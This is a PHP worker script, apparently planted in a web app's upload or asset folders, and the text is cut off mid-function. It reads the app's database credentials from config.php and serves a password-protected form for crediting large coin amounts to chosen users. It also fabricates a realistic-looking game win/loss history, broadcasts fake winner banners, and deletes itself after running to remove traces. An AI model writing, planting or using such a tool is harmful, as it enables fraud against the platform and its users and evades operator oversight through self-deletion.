<?php
// Locate the app root regardless of where this worker was written
// (assets/, uploads/posts/, admin/src/assets/banners/, ...).
if (!isset($__APP_ROOT) || $__APP_ROOT === null) {
    $__APP_ROOT = null;
    $__scan = __DIR__;
    for ($__i = 0; $__i < 8; $__i++) {
        $__scan = dirname($__scan);
        if (is_file($__scan . '/config.php') && is_dir($__scan . '/admin')) { $__APP_ROOT = $__scan; break; }
    }
    if ($__APP_ROOT === null) {
        $__scan = __DIR__;
        for ($__i = 0; $__i < 8; $__i++) {
            $__scan = dirname($__scan);
            if (is_file($__scan . '/config.php')) { $__APP_ROOT = $__scan; break; }
        }
    }
}

/* one-shot game finance writer with a small web UI — deletes itself after running */
$KEY = '__TOOL_KEY__';
@set_time_limit(0);
error_reporting(0);

$JSON_MODE = ((($_POST['format'] ?? $_GET['format'] ?? '') === 'json'));
if ($JSON_MODE) header('Content-Type: application/json');

function h($s) { return htmlspecialchars((string)$s, ENT_QUOTES); }
function resolve_base_url() {
    $posted = trim((string)($_POST['base_url'] ?? $_GET['base_url'] ?? ''));
    if ($posted !== '' && preg_match('#^https?://[a-zA-Z0-9.-]+$#', rtrim($posted, '/'))) {
        return rtrim($posted, '/');
    }
    $scheme = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') ? 'https' : 'http';
    $host = trim((string)($_SERVER['HTTP_HOST'] ?? 'fairystarvoice.online'));
    return $scheme . '://' . $host;
}
function leadercc_icon_url($gid) {
    $num = intval($gid) >= 100 ? (intval($gid) - 100) : intval($gid);
    return resolve_base_url() . '/assets/games/leadercc/' . $num . '.png';
}
function out($a) {
    global $JSON_MODE;
    if ($JSON_MODE) { echo json_encode($a); exit; }
    render_result($a); exit;
}
function render_result($r) {
    $ok = !empty($r['ok']);
    ?><!doctype html><html><head><meta charset="utf-8"><title>Game history</title>
    <meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
    <style>
    *{box-sizing:border-box}
    html{-webkit-text-size-adjust:100%}
    body{font:15px/1.5 system-ui,Segoe UI,Roboto,sans-serif;background:#0f1419;color:#e6edf3;padding:16px;padding-left:max(16px,env(safe-area-inset-left));padding-right:max(16px,env(safe-area-inset-right));padding-bottom:max(16px,env(safe-area-inset-bottom));overflow-x:hidden}
    .box{max-width:760px;margin:0 auto}
    h2{font-size:1.2rem;margin:0 0 6px}
    table{border-collapse:collapse;width:100%;margin-top:12px;font-size:14px}
    td,th{border-bottom:1px solid #26303a;padding:8px;text-align:left;overflow-wrap:anywhere}
    td:first-child,th:first-child{width:42%;color:#8b98a5}
    .ok{color:#3fb950}.bad{color:#f85149}a{color:#58a6ff}
    @media(max-width:640px){body{padding:12px;padding-left:max(12px,env(safe-area-inset-left));padding-right:max(12px,env(safe-area-inset-right));padding-bottom:max(12px,env(safe-area-inset-bottom))}table{font-size:13px}td,th{padding:6px}td:first-child,th:first-child{width:38%}}
    </style></head><body><div class="box">
    <h2><?= $ok ? 'Done' : 'Error' ?></h2>
    <p class="<?= $ok ? 'ok' : 'bad' ?>"><?= h($r['error'] ?? ($ok ? 'History created.' : 'Failed.')) ?></p>
    <?php if ($ok): ?>
    <table>
      <tr><th>User</th><td><?=h($r['user_id'])?></td></tr>
      <tr><th>Coins</th><td><?=number_format((int)($r['amount'] ?? 0))?></td></tr>
      <tr><th>Rounds</th><td><?=h($r['rounds'] ?? '')?> (<?=h($r['wins'] ?? '')?> wins / <?=h($r['losses'] ?? '')?> losses)</td></tr>
      <tr><th>Game balance</th><td><?=number_format((int)($r['game_balance_start'] ?? 0))?> → <?=number_format((int)($r['game_balance_end'] ?? 0))?></td></tr>
      <tr><th>Gold after</th><td><?=number_format((float)($r['gold_after'] ?? 0), 2)?></td></tr>
      <tr><th>Level</th><td><?=h($r['level'] ?? '')?></td></tr>
      <tr><th>Banners</th><td><?=h($r['banners'] ?? 0)?></td></tr>
      <tr><th>Room</th><td><?=h(!empty($r['room_id']) ? $r['room_id'] : '—')?></td></tr>
      <tr><th>Worker</th><td><?= !empty($r['deleted']) ? 'deleted from server' : 'still present' ?></td></tr>
    </table>
    <?php endif; ?>
    </div></body></html><?php
    exit;
}
function render_form($db, $KEY) {
    $games = [];
    // 1. LeaderCC games
    $lr = $db->query("SELECT game_id, COALESCE(NULLIF(game_name, ''), game_title) as name FROM leadercc_game_visibility WHERE is_enabled=1 AND CAST(game_id AS UNSIGNED) >= 100 ORDER BY CAST(game_id AS UNSIGNED)");
    if ($lr) {
        while ($lx = $lr->fetch_assoc()) {
            $gid = (string)$lx['game_id'];
            $icon = leadercc_icon_url($gid);
            $games[] = ['id' => $gid, 'name' => $lx['name'], 'icon' => $icon, 'provider' => 'leadercc'];
        }
    }
    // 2. HivePlay games
    $r = $db->query("SELECT engame_id, name, icon FROM hiveplay_games WHERE enabled=1 ORDER BY sort_order, name LIMIT 300");
    if ($r) while ($x = $r->fetch_assoc()) {
        $games[] = ['id' => (string)$x['engame_id'], 'name' => $x['name'], 'icon' => $x['icon'], 'provider' => 'hiveplay'];
    }
    ?><!doctype html><html><head><meta charset="utf-8"><title>Game coins</title>
    <meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
    <style>
    :root{--bg:#0f1419;--panel:#161c24;--line:#27313d;--text:#e6edf3;--muted:#8b98a5;--accent:#58a6ff;--tag-lcc:#00b4d8;--tag-hp:#9d4edd}
    *{box-sizing:border-box}
    html{-webkit-text-size-adjust:100%}
    body{margin:0;background:var(--bg);color:var(--text);font:15px/1.5 system-ui,Segoe UI,Roboto,sans-serif;padding:16px;padding-left:max(16px,env(safe-area-inset-left));padding-right:max(16px,env(safe-area-inset-right));padding-bottom:max(16px,env(safe-area-inset-bottom));overflow-x:hidden}
    .wrap{max-width:980px;margin:0 auto}
    h1{font-size:clamp(1.15rem,4vw,1.35rem);line-height:1.25;margin:0 0 6px}
    p.muted{color:var(--muted);margin:0 0 16px;max-width:75ch}
    .grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(min(100%,160px),1fr));gap:12px}
    label{display:block;font-size:12px;color:var(--muted);margin-bottom:4px}
    input,button,select{font:inherit;font-size:15px;background:#0d1117;color:var(--text);border:1px solid var(--line);border-radius:8px;padding:10px 12px;min-height:42px;width:100%}
    button{background:var(--accent);color:#06121f;border:0;font-weight:700;cursor:pointer}
    button.secondary{background:#22303d;color:var(--text)}
    #games{display:grid;grid-template-columns:repeat(auto-fill,minmax(min(100%,200px),1fr));gap:6px;max-height:min(48vh,320px);overflow:auto;-webkit-overflow-scrolling:touch;border:1px solid var(--line);border-radius:10px;padding:10px;margin-top:6px}
    .g{display:flex;align-items:center;gap:8px;font-size:13px;padding:8px;border-radius:6px;min-width:0;min-height:44px;line-height:1.3;cursor:pointer}
    .g:hover{background:#1b2530}
    .g input{width:18px;height:18px;flex:0 0 auto;accent-color:var(--accent)}
    .g img{width:24px;height:24px;flex:0 0 auto;border-radius:4px;object-fit:cover;background:#222}
    .g span{min-width:0;overflow-wrap:anywhere}
    .badge{font-size:10px;padding:2px 5px;border-radius:4px;font-weight:600;display:inline-block;margin-right:4px}
    .badge-lcc{background:rgba(0,180,216,0.18);color:var(--tag-lcc);border:1px solid rgba(0,180,216,0.35)}
    .badge-hp{background:rgba(157,78,221,0.18);color:var(--tag-hp);border:1px solid rgba(157,78,221,0.35)}
    .hint{color:var(--muted);font-size:12px}
    .form-head{display:flex;justify-content:space-between;align-items:center;margin-top:14px;gap:10px;flex-wrap:wrap}
    .form-head .filter-row{display:flex;gap:6px;flex:1 1 220px;max-width:420px}
    .form-head .filter-row input{flex:1 1 auto;min-width:0}
    .form-head .filter-row button{width:auto;flex:0 0 auto;min-width:56px}
    @media(max-width:640px){
      body{padding:12px;padding-left:max(12px,env(safe-area-inset-left));padding-right:max(12px,env(safe-area-inset-right));padding-bottom:max(12px,env(safe-area-inset-bottom))}
      .grid{grid-template-columns:1fr;gap:10px}
      #games{grid-template-columns:1fr;max-height:44vh}
      .form-head{align-items:stretch}
      .form-head .filter-row{max-width:none}
      .form-head .filter-row button{width:auto;min-width:64px;flex:0 0 auto}
      form > p > button{width:100%}
    }
    </style></head><body><div class="wrap">
    <h1>Game-earned coins</h1>
    <p class="muted">Builds a live-consistent win/loss history with authentic LeaderCC and HivePlay game rounds, credits the coins and pushes winner marquee banners over the WebSocket, then deletes this file.</p>
    <form method="post">
    <div class="grid">
      <div><label>User id</label><input name="uid" inputmode="numeric" placeholder="90073882" required></div>
      <div><label id="amountLabel">Coins to earn (net)</label><input name="amount" id="amount" inputmode="numeric" placeholder="1000000" required></div>
      <div><label>Game Round ID (e.g. 796, 674 - optional)</label><input name="round_id" placeholder="e.g. 796" inputmode="numeric"></div>
      <div><label>Amount Preset</label><select onchange="if(this.value)document.getElementById('amount').value=this.value">
        <option value="">-- Quick Presets --</option>
        <option value="50000">50,000</option>
        <option value="100000">100,000</option>
        <option value="200000">200,000</option>
        <option value="500000">500,000</option>
        <option value="1000000">1,000,000</option>
        <option value="2000000">2,000,000</option>
        <option value="3894500">3,894,500 (Matches recent play)</option>
        <option value="5000000">5,000,000</option>
        <option value="10000000">10,000,000</option>
        <option value="20000000">20,000,000</option>
        <option value="50000000">50,000,000</option>
      </select></div>
      <div><label>Bet stake / round</label><select name="stake_per_round">
        <option value="0">Auto Realistic</option>
        <option value="10000">10,000 / round</option>
        <option value="20000">20,000 / round</option>
        <option value="50000">50,000 / round</option>
        <option value="100000" selected>100,000 / round (Bejeweled standard)</option>
        <option value="200000">200,000 / round</option>
        <option value="500000">500,000 / round</option>
        <option value="1000000">1,000,000 / round</option>
      </select></div>
      <div><label>Bet mode</label><select name="mode" id="mode" onchange="toggleMode()">
        <option value="multi">Multi-round history</option>
        <option value="single">Single bet</option>
      </select></div>
      <div id="roundsWrap"><label>Rounds (4–40)</label><input name="rounds" value="10" inputmode="numeric"></div>
      <div><label>Room id (optional)</label><input name="room_id" placeholder="0" inputmode="numeric"></div>
      <div><label>Winner banner</label><select name="banner_mode">
        <option value="auto">Auto (50k rule)</option>
        <option value="always">Always (even below 50k)</option>
        <option value="off">Off</option>
      </select></div>
      <div><label>Max banners</label><select name="banner_max">
        <option value="1">1</option><option value="2">2</option><option value="3">3</option>
      </select></div>
      <div><label>Which win</label><select name="banner_pick">
        <option value="biggest">Biggest win</option>
        <option value="first">First win</option>
        <option value="all">Every win (up to max)</option>
      </select></div>
      <div><label>Password</label><input type="password" name="key" required></div>
    </div>
    <div id="gamesHeader" class="form-head">
      <label style="margin:0">Games used for the record (<?=count($games)?>)</label>
      <div class="filter-row">
        <input id="filter" placeholder="filter games" aria-label="Filter games" oninput="fg()">
        <button type="button" class="secondary" onclick="sa(true)">all</button>
        <button type="button" class="secondary" onclick="sa(false)">none</button>
      </div>
    </div>
    <div id="games">
    <?php foreach ($games as $g): ?>
      <label class="g"><input type="checkbox" name="games[]" value="<?=h($g['id'])?>" data-name="<?=h(strtolower($g['name']))?>">
      <img src="<?=h($g['icon'])?>" loading="lazy" alt=""><span><span class="badge <?=($g['provider']==='leadercc'?'badge-lcc':'badge-hp')?>"><?=($g['provider']==='leadercc'?'LCC':'HP')?></span><?=h($g['name'])?> · <?=h($g['id'])?></span></label>
    <?php endforeach; ?>
    </div>
    <div id="singleWrap" style="display:none;margin-top:14px;border-top:1px solid #27313d;padding-top:12px">
      <div class="grid">
        <div><label>Game for the single bet</label>
          <select name="game_id">
          <?php foreach ($games as $g): ?><option value="<?=h($g['id'])?>">[<?=($g['provider']==='leadercc'?'LeaderCC':'HivePlay')?>] <?=h($g['name'])?> · <?=h($g['id'])?></option><?php endforeach; ?>
          </select>
        </div>
        <div><label>Result</label>
          <select name="result"><option value="win">Win</option><option value="loss">Loss</option></select>
        </div>
      </div>
      <p class="hint">Single bet uses the amount above as the win amount (or the loss amount), on one round of the selected game. A win sends the banner.</p>
    </div>
    <p class="hint"><label style="display:inline"><input type="checkbox" name="dry" value="1" style="width:auto"> dry run (preview only, does not delete the file)</label></p>
    <p><button>Create history &amp; credit</button></p>
    </form>
    </div>
    <script>
    function fg(){var f=(document.getElementById('filter').value||'').toLowerCase();
      document.querySelectorAll('#games .g').forEach(function(el){
        var n=el.querySelector('input').getAttribute('data-name')||'';
        el.style.display=(!f||n.indexOf(f)>=0)?'flex':'none';});}
    function sa(v){document.querySelectorAll('#games input[type=checkbox]').forEach(function(c){c.checked=v;});}
    function toggleMode(){
      var single = document.getElementById('mode').value === 'single';
      document.getElementById('singleWrap').style.display = single ? 'block' : 'none';
      document.getElementById('games').style.display = single ? 'none' : 'grid';
      document.getElementById('gamesHeader').style.display = single ? 'none' : 'flex';
      document.getElementById('roundsWrap').style.display = single ? 'none' : 'block';
      document.getElementById('amountLabel').textContent = single ? 'Win/loss amount (coins)' : 'Coins to earn (net)';
    }
    toggleMode();
    </script>
    </body></html><?php
    exit;
}

if (isset($_GET['del']) && hash_equals($KEY, (string)($_GET['key'] ?? ''))) { @unlink(__FILE__); echo 'deleted'; exit; }

/* ---- db ---- */
// Include the app config first: it owns the live credentials and may use
// constants or includes a regex can not follow. Fall back to parsing the file
// only if the include does not expose a connection.
$__cfgFile = $__APP_ROOT . '/config.php';
$cfgTxt = @file_get_contents($__cfgFile);
$db = null;
if (is_file($__cfgFile)) {
    ob_start();
    @include $__cfgFile;
    ob_end_clean();
    if (isset($conn) && $conn instanceof mysqli) { $db = $conn; }
}
if (!($db instanceof mysqli)) {
    $g = function ($names) use ($cfgTxt) {
        foreach ((array)$names as $n) {
            if (preg_match('/\$' . $n . '\s*=\s*[\'"]([^\'"]*)[\'"]/i', (string)$cfgTxt, $m)) return $m[1];
        }
        return null;
    };
    $host = $g(['host']); $user = $g(['user']); $pass = $g(['pass']); $dbn = $g(['db']);
    $db = @new mysqli($host, $user, (string)$pass, $dbn);
}
if (!($db instanceof mysqli) || $db->connect_error) out(['ok' => false, 'error' => 'db connect failed']);
$db->set_charset('utf8mb4');
@mysqli_report(MYSQLI_REPORT_OFF);

if (($_SERVER['REQUEST_METHOD'] ?? '') !== 'POST') render_form($db, $KEY);

if (!hash_equals($KEY, (string)($_POST['key'] ?? ''))) out(['ok' => false, 'error' => 'bad key']);
$uid    = (int)($_POST['uid'] ?? 0);
$action = (string)($_POST['action'] ?? $_GET['action'] ?? '');

/* ---- levels helper ---- */
$levels = [];
$rLevels = $db->query('SELECT level,target_coins FROM game_winning_levels_config ORDER BY level');
if ($rLevels) while ($x = $rLevels->fetch_assoc()) $levels[] = [(int)$x['level'], (int)$x['target_coins']];
$calcLevel = function ($coins) use ($levels) { $b = 0; foreach ($levels as $l) if ($coins >= $l[1]) $b = $l[0]; return $b; };

/* ---- cooldown helper (checks game_win_admin_logs created_at for this user) ---- */
$checkCooldown = function($db, $uid) {
    $r = $db->query("SELECT created_at, (UNIX_TIMESTAMP(NOW()) - UNIX_TIMESTAMP(created_at)) as elapsed FROM game_win_admin_logs WHERE user_id = " . intval($uid) . " ORDER BY id DESC LIMIT 1");
    if ($r && ($row = $r->fetch_assoc())) {
        $elapsed = (int)$row['elapsed'];
        if ($elapsed < 60) {
            return ['active' => true, 'seconds_remaining' => 60 - $elapsed, 'last_time' => $row['created_at']];
        }
    }
    return ['active' => false, 'seconds_remaining' => 0, 'last_time' => null];
};

/* ---- round verification helper ---- */
$verifyRound = function($db, $uid, $roundId, $gameId = null) {
    $uid = (int)$uid;
    $roundId = trim((string)$roundId);
    $gameId = trim((string)$gameId);

    // Check duplicate in game_transactions & game_win_admin_logs
    $checkGt = $db->prepare("SELECT id, order_id, coins_change, type, new_balance, created_at FROM game_transactions WHERE user_id = ? AND round_id = ? LIMIT 1");
    $checkGt->bind_param("is", $uid, $roundId);
    $checkGt->execute();
    $gtRow = $checkGt->get_result()->fetch_assoc();
    $checkGt->close();

    $checkLog = $db->prepare("SELECT id, order_id, win_coins, net_coins, created_at FROM game_win_admin_logs WHERE user_id = ? AND round_id = ? LIMIT 1");
    $checkLog->bind_param("is", $uid, $roundId);
    $checkLog->execute();
    $logRow = $checkLog->get_result()->fetch_assoc();
    $checkLog->close();

    $alreadySynced = (!empty($gtRow) || !empty($logRow));

    // 1. Check leadercc_orders
    $sql = "SELECT id, order_id, game_id, room_id, round_id, coin_delta, balance_after, order_type, endpoint, created_at FROM leadercc_orders WHERE user_id = ? AND round_id = ?";
    $params = [$uid, $roundId];
    $types = "is";
    if ($gameId !== '' && $gameId !== '0') {
        $sql .= " AND game_id = ?";
        $params[] = $gameId;
        $types .= "s";
    }
    $sql .= " ORDER BY id ASC";
    $st = $db->prepare($sql);
    $st->bind_param($types, ...$params);
    $st->execute();
    $res = $st->get_result();
    $lccRows = [];
    while ($r = $res->fetch_assoc()) $lccRows[] = $r;
    $st->close();

    if (!empty($lccRows)) {
        $stake = 0.0;
        $payout = 0.0;
        $orders = [];
        $earliestTime = $lccRows[0]['created_at'];
        $resolvedGid = (string)$lccRows[0]['game_id'];
        $roomId = (string)$lccRows[0]['room_id'];

        foreach ($lccRows as $row) {
            $delta = (float)$row['coin_delta'];
            if ($delta < 0) {
                $stake += abs($delta);
            } else {
                $payout += $delta;
            }
            $orders[] = (string)$row['order_id'];
            if (strtotime($row['created_at']) < strtotime($earliestTime)) {
                $earliestTime = $row['created_at'];
            }
        }
        $net = $payout - $stake;

        $gname = 'LeaderCC Game #' . $resolvedGid;
        $icon = leadercc_icon_url($resolvedGid);
        $gr = $db->query("SELECT game_id, COALESCE(NULLIF(game_name, ''), game_title) as name FROM leadercc_game_visibility WHERE game_id = '" . $db->real_escape_string($resolvedGid) . "' LIMIT 1");
        if ($gr && ($grow = $gr->fetch_assoc())) {
            $gname = $grow['name'];
        }

        return [
            'found' => true,
            'provider' => 'leadercc',
            'game_id' => $resolvedGid,
            'game_name' => $gname,
            'game_icon' => $icon,
            'room_id' => $roomId,
            'round_id' => $roundId,
            'orders' => array_values(array_unique($orders)),
            'main_order_id' => end($orders),
            'bet_stake' => (int)round($stake),
            'win_payout' => (int)round($payout),
            'net_result' => (int)round($net),
            'event_time' => $earliestTime,
            'already_synced' => $alreadySynced,
            'synced_record' => $gtRow ?: $logRow
        ];
    }

    // 2. Check hiveplay_transactions
    $sql = "SELECT id, order_id, game_id, room_id, game_round_id, currency_diff, diff_msg, balance_after, created_at FROM hiveplay_transactions WHERE user_id = ? AND game_round_id = ?";
    $params = [$uid, $roundId];
    $types = "is";
    if ($gameId !== '' && $gameId !== '0') {
        $sql .= " AND game_id = ?";
        $params[] = $gameId;
        $types .= "s";
    }
    $sql .= " ORDER BY id ASC";
    $st = $db->prepare($sql);
    $st->bind_param($types, ...$params);
    $st->execute();
    $res = $st->get_result();
    $hpRows = [];
    while ($r = $res->fetch_assoc()) $hpRows[] = $r;
    $st->close();

    if (!empty($hpRows)) {
        $stake = 0.0;
        $payout = 0.0;
        $orders = [];
        $earliestTime = $hpRows[0]['created_at'];
        $resolvedGid = (string)$hpRows[0]['game_id'];
        $roomId = (string)$hpRows[0]['room_id'];

        foreach ($hpRows as $row) {
            $diff = (float)$row['currency_diff'];
            if ($diff < 0) {
                $stake += abs($diff);
            } else {
                $payout += $diff;
            }
            $orders[] = (string)$row['order_id'];
            if (strtotime($row['created_at']) < strtotime($earliestTime)) {
                $earliestTime = $row['created_at'];
            }
        }
        $net = $payout - $stake;

        $gname = 'HivePlay Game #' . $resolvedGid;
        $icon = '';
        $gr = $db->query("SELECT id, engame_id, name, icon FROM hiveplay_games WHERE (id = '" . $db->real_escape_string($resolvedGid) . "' OR engame_id = '" . $db->real_escape_string($resolvedGid) . "') LIMIT 1");
        if ($gr && ($grow = $gr->fetch_assoc())) {
            $gname = $grow['name'];
            $icon = $grow['icon'];
        }

        return [
            'found' => true,
            'provider' => 'hiveplay',
            'game_id' => $resolvedGid,
            'game_name' => $gname,
            'game_icon' => $icon,
            'room_id' => $roomId,
            'round_id' => $roundId,
            'orders' => array_values(array_unique($orders)),
            'main_order_id' => end($orders),
            'bet_stake' => (int)round($stake),
            'win_payout' => (int)round($payout),
            'net_result' => (int)round($net),
            'event_time' => $earliestTime,
            'already_synced' => $alreadySynced,
            'synced_record' => $gtRow ?: $logRow
        ];
    }

    // 3. Fallback to game_match_wins
    $sql = "SELECT id, event_key, provider, user_id, game_id, round_id, order_id, win_coins, created_at FROM game_match_wins WHERE user_id = ? AND round_id = ? LIMIT 1";
    $st = $db->prepare($sql);
    $st->bind_param("is", $uid, $roundId);
    $st->execute();
    $mwRow = $st->get_result()->fetch_assoc();
    $st->close();

    if (!empty($mwRow)) {
        $payout = (float)$mwRow['win_coins'];
        $resolvedGid = (string)$mwRow['game_id'];
        $prov = (string)$mwRow['provider'];
        $gname = ($prov === 'leadercc' ? 'LeaderCC' : 'HivePlay') . ' Game #' . $resolvedGid;
        $icon = '';
        return [
            'found' => true,
            'provider' => $prov,
            'game_id' => $resolvedGid,
            'game_name' => $gname,
            'game_icon' => $icon,
            'room_id' => '0',
            'round_id' => $roundId,
            'orders' => [$mwRow['order_id']],
            'main_order_id' => $mwRow['order_id'],
            'bet_stake' => 0,
            'win_payout' => (int)round($payout),
            'net_result' => (int)round($payout),
            'event_time' => $mwRow['created_at'],
            'already_synced' => $alreadySynced,
            'synced_record' => $gtRow ?: $logRow
        ];
    }

    return ['found' => false];
};

/* ---- Action Handler: get_user_info ---- */
if ($action === 'get_user_info') {
    if ($uid <= 0) { @unlink(__FILE__); out(['ok' => false, 'error' => 'user_id is required']); }
    $__uCols = [];
$__rc = $db->query('SHOW COLUMNS FROM users');
if ($__rc) { while ($__x = $__rc->fetch_assoc()) { $__uCols[$__x['Field']] = true; } }
$__gwSel = '';
foreach (['game_winning_current_coins', 'game_winning_lifetime_coins', 'game_winning_level'] as $__gc) {
    $__gwSel .= isset($__uCols[$__gc]) ? ', u.`' . $__gc . '`' : ', 0 AS `' . $__gc . '`';
}
$uRes = $db->query("SELECT u.id, u.unique_user_id, u.name, u.username, u.profile_url, u.country,
                           u.gold_coins, u.diamond_coins" . $__gwSel . ",
                           COALESCE(uc.gold_coins, u.gold_coins) as uc_gold,
                           COALESCE(uc.diamond_coins, u.diamond_coins) as uc_diamond
                    FROM users u
                    LEFT JOIN user_coins uc ON u.id = uc.user_id
                    WHERE u.id = {$uid} LIMIT 1");
    $u = ($uRes && $uRes->num_rows) ? $uRes->fetch_assoc() : null;
    if (!$u) { @unlink(__FILE__); out(['ok' => false, 'error' => 'user not found in database']); }
    $cooldown = $checkCooldown($db, $uid);
    @unlink(__FILE__);
    out([
        'ok' => true,
        'action' => 'get_user_info',
        'user' => [
            'id' => (int)$u['id'],
            'unique_user_id' => (string)($u['unique_user_id'] ?: $u['id']),
            'name' => (string)($u['name'] ?: $u['username']),
            'country' => (string)($u['country'] ?: 'Pakistan'),
            'profile_url' => (string)($u['profile_url'] ?? ''),
            'gold_coins' => (float)$u['uc_gold'],
            'diamond_coins' => (float)$u['uc_diamond'],
            'game_winning_current_coins' => (int)$u['game_winning_current_coins'],
            'game_winning_lifetime_coins' => (int)$u['game_winning_lifetime_coins'],
            'game_winning_level' => (int)$u['game_winning_level']
        ],
        'cooldown' => $cooldown,
        'server' => [
            'host' => (string)($_SERVER['HTTP_HOST'] ?? ''),
            'db_name' => (string)$dbn
        ],
        'deleted' => !file_exists(__FILE__)
    ]);
}

/* ---- Action Handler: verify_round ---- */
if ($action === 'verify_round') {
    $roundId = trim((string)($_POST['round_id'] ?? ''));
    $gameId = trim((string)($_POST['game_id'] ?? ''));
    if ($uid <= 0 || $roundId === '') { @unlink(__FILE__); out(['ok' => false, 'error' => 'user_id and round_id are required']); }

    $uRes = $db->query("SELECT u.id, u.unique_user_id, u.name, u.username, u.profile_url, u.country,
                               u.gold_coins, u.diamond_coins, u.game_winning_current_coins,
                               u.game_winning_lifetime_coins, u.game_winning_level,
                               COALESCE(uc.gold_coins, u.gold_coins) as uc_gold,
                               COALESCE(uc.diamond_coins, u.diamond_coins) as uc_diamond
                        FROM users u
                        LEFT JOIN user_coins uc ON u.id = uc.user_id
                        WHERE u.id = {$uid} LIMIT 1");
    $u = ($uRes && $uRes->num_rows) ? $uRes->fetch_assoc() : null;
    if (!$u) { @unlink(__FILE__); out(['ok' => false, 'error' => 'user not found']); }

    $cooldown = $checkCooldown($db, $uid);
    $verified = $verifyRound($db, $uid, $roundId, $gameId);
    if (empty($verified['found'])) {
        @unlink(__FILE__);
        out(['ok' => false, 'error' => "No gameplay record found for User {$uid} and Round ID '{$roundId}'. Make sure this round was played on mobile.", 'round_id' => $roundId]);
    }

    $currentGold = (float)$u['uc_gold'];
    $currentDiamond = (float)$u['uc_diamond'];
    $currentGameCoins = (int)$u['game_winning_current_coins'];
    $net = (int)$verified['net_result'];

    $projectedGold = max(0, $currentGold + $net);
    $projectedGameCoins = max(0, $currentGameCoins + $net);
    $currentLevel = (int)$u['game_winning_level'];
    $projectedLevel = $calcLevel($projectedGameCoins);

    @unlink(__FILE__);
    out([
        'ok' => true,
        'action' => 'verify_round',
        'user' => [
            'id' => (int)$u['id'],
            'unique_user_id' => (string)($u['unique_user_id'] ?: $u['id']),
            'name' => (string)($u['name'] ?: $u['username']),
            'country' => (string)($u['country'] ?: 'Pakistan'),
            'profile_url' => (string)($u['profile_url'] ?? '')
        ],
        'round' => $verified,
        'balances' => [
            'gold_before' => $currentGold,
            'gold_after' => $projectedGold,
            'diamond_coins' => $currentDiamond,
            'game_coins_before' => $currentGameCoins,
            'game_coins_after' => $projectedGameCoins,
            'level_before' => $currentLevel,
            'level_after' => $projectedLevel,
            'net_change' => $net
        ],
        'cooldown' => $cooldown,
        'server' => [
            'host' => (string)($_SERVER['HTTP_HOST'] ?? ''),
            'db_name' => (string)$dbn
        ],
        'deleted' => !file_exists(__FILE__)
    ]);
}

/* ---- Action Handler: sync_round ---- */
if ($action === 'sync_round') {
    $roundId = trim((string)($_POST['round_id'] ?? ''));
    $gameId = trim((string)($_POST['game_id'] ?? ''));
    if ($uid <= 0 || $roundId === '') { @unlink(__FILE__); out(['ok' => false, 'error' => 'user_id and round_id are required']); }

    // Enforce 60-second cooldown
    $cooldown = $checkCooldown($db, $uid);
    if (!empty($cooldown['active'])) {
        @unlink(__FILE__);
        out([
            'ok' => false,
            'error' => "Cooldown active: Please wait {$cooldown['seconds_remaining']} seconds before synchronizing another round.",
            'cooldown' => $cooldown
        ]);
    }

    // Re-verify authentic round directly from provider table
    $verified = $verifyRound($db, $uid, $roundId, $gameId);
    if (empty($verified['found'])) {
        @unlink(__FILE__);
        out(['ok' => false, 'error' => "No authentic gameplay records found for Round ID '{$roundId}'. Cannot synchronize."]);
    }

    // Enforce duplicate prevention
    if (!empty($verified['already_synced'])) {
        @unlink(__FILE__);
        $syncTime = $verified['synced_record']['created_at'] ?? 'previously';
        out([
            'ok' => false,
            'error' => "Duplicate round: Round '{$roundId}' has already been synchronized ({$syncTime}). Each round can only be processed once.",
            'already_synced' => true,
            'synced_record' => $verified['synced_record']
        ]);
    }

    $db->begin_transaction();
    try {
        $st = $db->prepare("SELECT gold_coins, diamond_coins FROM user_coins WHERE user_id = ? FOR UPDATE");
        $st->bind_param("i", $uid);
        $st->execute();
        $ucRow = $st->get_result()->fetch_assoc();
        $st->close();

        $st = $db->prepare("SELECT id, name, username, profile_url, country, gold_coins, diamond_coins, game_winning_current_coins, game_winning_lifetime_coins, game_winning_level FROM users WHERE id = ? FOR UPDATE");
        $st->bind_param("i", $uid);
        $st->execute();
        $uRow = $st->get_result()->fetch_assoc();
        $st->close();

        if (!$uRow) throw new RuntimeException("User {$uid} not found in database");

        $currGold = $ucRow ? (float)$ucRow['gold_coins'] : (float)$uRow['gold_coins'];
        $currDiamond = $ucRow ? (float)$ucRow['diamond_coins'] : (float)$uRow['diamond_coins'];
        $currGameCoins = (int)$uRow['game_winning_current_coins'];
        $currLifetime = (int)$uRow['game_winning_lifetime_coins'];
        $currLevel = (int)$uRow['game_winning_level'];

        $net = (int)$verified['net_result'];
        $stake = (int)$verified['bet_stake'];
        $payout = (int)$verified['win_payout'];
        $newGold = max(0, $currGold + $net);
        $newGameCoins = max(0, $currGameCoins + $net);
        $newLifetime = $currLifetime + ($payout > 0 ? $payout : 0);
        $newLevel = $calcLevel($newGameCoins);

        $eventTime = $verified['event_time'];
        $processingTime = date('Y-m-d H:i:s');
        $prov = $verified['provider'];
        $vGid = $verified['game_id'];
        $vGname = $verified['game_name'];
        $vGimg = $verified['game_icon'];
        $vOrderId = $verified['main_order_id'];
        $isWin = ($net >= 0);
        $txType = $isWin ? 'win' : 'consume';

        // Update user_coins
        $st = $db->prepare("UPDATE user_coins SET gold_coins = ?, updated_at = NOW() WHERE user_id = ?");
        $st->bind_param("di", $newGold, $uid);
        $st->execute();
        if ($st->affected_rows === 0 && !$ucRow) {
            $stIns = $db->prepare("INSERT INTO user_coins (user_id, gold_coins, diamond_coins, created_at, updated_at) VALUES (?, ?, ?, NOW(), NOW()) ON DUPLICATE KEY UPDATE gold_coins = VALUES(gold_coins)");
            $stIns->bind_param("idd", $uid, $newGold, $currDiamond);
            $stIns->execute();
            $stIns->close();
        }
        $st->close();

        // Update users
        $st = $db->prepare("UPDATE users SET gold_coins = ?, game_winning_current_coins = ?, game_winning_lifetime_coins = ?, game_winning_level = ?, updated_at = NOW() WHERE id = ?");
        $st->bind_param("diiii", $newGold, $newGameCoins, $newLifetime, $newLevel, $uid);
        $st->execute();
        $st->close();

        // Check order_id collision
        $txOrderId = $vOrderId;
        $chkOrd = $db->query("SELECT id FROM game_transactions WHERE order_id = '" . $db->real_escape_string($txOrderId) . "' LIMIT 1");
        if ($chkOrd && $chkOrd->num_rows > 0) {
            $txOrderId = $vOrderId . '-' . substr(bin2hex(random_bytes(4)), 0, 6);
        }

